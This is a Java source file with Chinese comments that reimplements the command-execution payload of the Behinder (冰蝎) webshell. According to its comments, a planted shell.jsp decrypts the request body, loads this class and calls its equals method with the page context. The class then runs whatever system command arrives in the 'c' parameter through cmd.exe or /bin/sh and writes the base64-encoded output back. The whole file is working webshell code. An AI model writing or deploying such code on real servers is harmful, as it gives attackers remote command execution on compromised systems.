import javax.servlet.*;
import javax.servlet.http.*;
import javax.servlet.jsp.PageContext;
import java.io.*;
import java.util.*;

/* 冰蝎 Java payload：约定类里有一个 equals(Object) 方法，
   服务端 shell.jsp 解密请求体得到本类字节码，加载后调用 newInstance().equals(pageContext)。
   这里复刻冰蝎 Cmd 功能：执行系统命令，把结果 base64(AES) 后回显。 */
public class Cmd {
    public boolean equals(Object obj) {
        try {
            PageContext pc = (PageContext) obj;
            HttpServletRequest req = (HttpServletRequest) pc.getRequest();
            HttpServletResponse resp = (HttpServletResponse) pc.getResponse();
            String cmd = req.getParameter("c");
            if (cmd == null) cmd = "id";
            java.util.List<String> cmds = new ArrayList<String>();
            if (System.getProperty("os.name").toLowerCase().contains("win")) {
                cmds.add("cmd.exe"); cmds.add("/c");
            } else {
                cmds.add("/bin/sh"); cmds.add("-c");
            }
            cmds.add(cmd);
            ProcessBuilder pb = new ProcessBuilder(cmds);
            pb.redirectErrorStream(true);
            Process p = pb.start();
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] buf = new byte[4096]; int n;
            while ((n = p.getInputStream().read(buf)) > 0) bos.write(buf, 0, n);
            String out = new String(bos.toByteArray(), "UTF-8");
            // 冰蝎用 AES-128-ECB 加密回显；这里先 base64 明文方便观察
            String b64 = Base64.getEncoder().encodeToString(out.getBytes("UTF-8"));
            resp.getWriter().write(b64);
        } catch (Exception e) {
            try { ((HttpServletResponse)((PageContext)obj).getResponse()).getWriter().write("ERR:"+e); } catch (Exception ignored) {}
        }
        return true;
    }
}
